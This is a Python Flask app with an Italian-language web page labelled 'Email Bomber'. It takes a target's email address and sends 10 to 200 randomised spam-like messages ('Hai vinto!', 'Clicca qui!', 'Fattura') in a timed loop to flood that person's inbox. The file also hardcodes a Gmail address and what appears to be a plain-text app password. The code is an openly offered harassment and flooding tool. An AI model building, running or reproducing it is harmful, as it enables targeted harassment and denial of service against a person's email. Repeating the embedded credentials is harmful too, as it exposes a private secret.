from flask import Flask, jsonify, request
import os
import random
import base64
import json
import urllib.request

app = Flask(__name__)

MY_EMAIL = 'jjbbbvc567@gmail.com'
MY_PASSWORD = 'ciwyqnbarhzcguvs'

def create_raw(to_email, subject, body):
    msg = f"From: {MY_EMAIL}\nTo: {to_email}\nSubject: {subject}\nContent-Type: text/plain; charset=UTF-8\n\n{body}"
    encoded = base64.urlsafe_b64encode(msg.encode()).decode()
    return encoded

def send_email(to_email, subject, body):
    try:
        raw = create_raw(to_email, subject, body)
        url = 'https://www.googleapis.com/upload/gmail/v1/users/me/messages/send?uploadType=media'
        req = urllib.request.Request(url)
        req.add_header('Content-Type', 'message/rfc822')
        req.add_header('Authorization', 'Basic ' + base64.b64encode((MY_EMAIL + ':' + MY_PASSWORD).encode()).decode())
        req.data = raw.encode()
        resp = urllib.request.urlopen(req, timeout=10)
        data = resp.read().decode()
        return {"ok": True, "data": data}
    except Exception as e:
        return {"ok": False, "error": str(e)}

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0f0f23;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.container{background:#1a1a3e;border-radius:20px;padding:30px;width:100%;max-width:400px;text-align:center}
h1{font-size:28px;margin-bottom:20px}
input,select{width:100%;padding:15px;margin:10px 0;border-radius:12px;border:none;font-size:16px;background:#2a2a5e;color:#fff}
.btn{width:100%;padding:15px;margin:10px 0;border-radius:12px;border:none;font-size:18px;font-weight:bold;cursor:pointer}
.btn-test{background:#4CAF50;color:#fff}
.btn-bomb{background:#f44336;color:#fff}
.status{margin:15px 0;padding:15px;border-radius:12px;background:#2a2a5e;font-size:16px;display:none}
.counter{font-size:48px;font-weight:bold;color:#f44336;margin:20px 0;display:none}
</style>
</head>
<body>
<div class="container">
<h1>💣 EMAIL BOMBER</h1>
<input type="email" id="email" placeholder="Email della persona">
<select id="count">
<option value="10">10 email</option>
<option value="50">50 email</option>
<option value="100">100 email</option>
<option value="200">200 email</option>
</select>
<button class="btn btn-test" onclick="test()">📧 TEST</button>
<button class="btn btn-bomb" onclick="bomb()">💣 BOMBARDA</button>
<div class="counter" id="counter">0</div>
<div class="status" id="status"></div>
</div>
<script>
function show(msg,color){
var s=document.getElementById('status');
s.style.display='block';
s.style.background=color;
s.innerHTML=msg;
}
function test(){
show('Test in corso...','#333');
var email=document.getElementById('email').value;
if(!email){show('Metti un email!','#f44336');return;}
fetch('/send?to='+encodeURIComponent(email)+'&count=1').then(function(r){return r.json()}).then(function(d){
if(d.ok){show('✅ Funziona! Email inviata!','#4CAF50');}
else{show('❌ Errore: '+d.error,'#f44336');}
});
}
function bomb(){
var email=document.getElementById('email').value;
var count=document.getElementById('count').value;
if(!email){show('Metti un email!','#f44336');return;}
show('Bombardamento in corso...','#333');
document.getElementById('counter').style.display='block';
var sent=0;
var interval=setInterval(function(){
fetch('/send?to='+encodeURIComponent(email)+'&count=1').then(function(r){return r.json()}).then(function(d){
sent++;
document.getElementById('counter').innerHTML=sent+' / '+count;
if(sent>=parseInt(count)){
clearInterval(interval);
show('✅ Completato! '+sent+' email inviate!','#4CAF50');
}
});
},500);
}
</script>
</body>
</html>'''

@app.route('/send')
def send():
    to_email = request.args.get('to', '')
    count = int(request.args.get('count', 1))
    subjects = ['Offerta!', 'Fattura', 'Ordine', 'Account', 'Premio', 'Newsletter', 'Conferma', 'Avviso']
    bodies = ['Clicca qui!', 'Allegato', 'Confermato', 'Verifica', 'Hai vinto!', 'Aggiornamenti', 'Riepilogo', 'Importante!']
    results = []
    sent = 0
    for i in range(count):
        subj = random.choice(subjects) + ' #' + str(random.randint(1000,9999))
        body = random.choice(bodies)
        result = send_email(to_email, subj, body)
        results.append(result)
        if result['ok']:
            sent += 1
    return jsonify({"ok": sent > 0, "sent": sent, "total": count, "details": results[:3]})

@app.route('/debug')
def debug():
    result = send_email(MY_EMAIL, 'Debug Test', 'Se leggi questo Gmail funziona!')
    return jsonify(result)

port = int(os.environ.get('PORT', 10000))
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=port)